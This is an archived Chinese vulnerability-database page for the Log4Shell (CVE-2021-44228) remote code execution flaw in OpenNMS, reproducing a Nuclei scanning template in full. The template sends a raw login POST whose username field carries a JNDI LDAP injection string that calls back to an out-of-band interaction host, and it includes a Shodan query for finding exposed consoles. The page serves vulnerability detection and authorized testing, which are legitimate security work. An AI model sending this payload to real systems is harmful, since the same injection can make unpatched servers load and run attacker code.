---
title: 'opennms-log4j-rce: OpenNMS - JNDI Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: opennms
product: OpenNMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opennms-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/sHPvkaCVYABCBGQHUsNwdLArjZx9_4ogqTKViJICFqoOQRRVbmFZ5aPQEpnRDbj43xJjJHcPoebuQdZ3WDA8Rs5IITCTXz2BmF2BqqTGAEFeyaavVyH9r9M81w
references:
- https://www.opennms.com/en/blog/2021-12-10-opennms-products-affected-by-apache-log4j-vulnerability-cve-2021-44228/
- https://opennms.discourse.group/t/verifying-cve-2021-44228-mitigations-in-opennms/2370
- https://cve.imfht.com/poc_detail/b575af3ad859c8d144014c0cba8db67588aebf33
- https://github.com/advisories/GHSA-5m5f-qg8r-p9qf
- https://horizon3.ai/attack-research/attack-blogs/the-long-tail-of-log4shell-exploitation/
- https://opennms.discourse.group/t/cve-2021-44228-apache-log4j-vulnerability/2366
---

# opennms-log4j-rce: OpenNMS - JNDI Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sHPvkaCVYABCBGQHUsNwdLArjZx9_4ogqTKViJICFqoOQRRVbmFZ5aPQEpnRDbj43xJjJHcPoebuQdZ3WDA8Rs5IITCTXz2BmF2BqqTGAEFeyaavVyH9r9M81w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenNMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenNMS JNDI is susceptible to remote code execution via Apache Log4j 2.14.1 and before. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled.

## PoC

```yaml
id: opennms-log4j-rce

info:
  name: OpenNMS - JNDI Remote Code Execution (Apache Log4j)
  author: johnk3r
  severity: critical
  description: |
    OpenNMS JNDI is susceptible to remote code execution via Apache Log4j 2.14.1 and before. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled.
  reference:
    - https://www.horizon3.ai/the-long-tail-of-log4shell-exploitation/
    - https://www.opennms.com/en/blog/2021-12-10-opennms-products-affected-by-apache-log4j-vulnerability-cve-2021-44228/
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:opennms:horizon:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"OpenNMS Web Console"
    product: horizon
    vendor: opennms
  tags: jndi,log4j,rce,opennms,cve,cve2021,kev,oast,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        POST /opennms/j_spring_security_check HTTP/1.1
        Referer: {{RootURL}}/opennms/login.jsp
        Content-Type: application/x-www-form-urlencoded

        j_username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.postdata.{{interactsh-url}}}&j_password=password&Login=&j_usergroups=

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a0047304502206814c3a1df924e136e40db613cedf8d1e7db1f496c2442f58a2a90560066cf090221009e7dcb982fb23fc7dace49de8fe7c8ed4f4ca891469272e34e0bfc44a8bf8cfc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opennms-log4j-rce-opennms-jndi-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_opennms-log4j-rce-opennms-jndi-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opennms-log4j-rce.yaml
- https://www.opennms.com/en/blog/2021-12-10-opennms-products-affected-by-apache-log4j-vulnerability-cve-2021-44228/
- https://opennms.discourse.group/t/verifying-cve-2021-44228-mitigations-in-opennms/2370
- https://cve.imfht.com/poc_detail/b575af3ad859c8d144014c0cba8db67588aebf33
- https://github.com/advisories/GHSA-5m5f-qg8r-p9qf
- https://horizon3.ai/attack-research/attack-blogs/the-long-tail-of-log4shell-exploitation/
- https://opennms.discourse.group/t/cve-2021-44228-apache-log4j-vulnerability/2366
